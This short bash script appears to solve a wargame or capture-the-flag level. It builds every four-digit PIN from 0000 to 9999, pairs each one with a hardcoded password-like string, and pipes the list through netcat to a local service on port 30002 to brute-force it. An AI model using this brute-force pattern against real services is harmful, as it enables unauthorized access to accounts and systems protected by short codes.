#!/bin/bash

for i in {0000..9999}
do 
	echo gKXDTAXnIz3OBxiPjRZ2uqutUlPZrBsw $i >> attempt.txt
done

cat attempt.txt | nc 127.0.0.1 30002 > response.txt

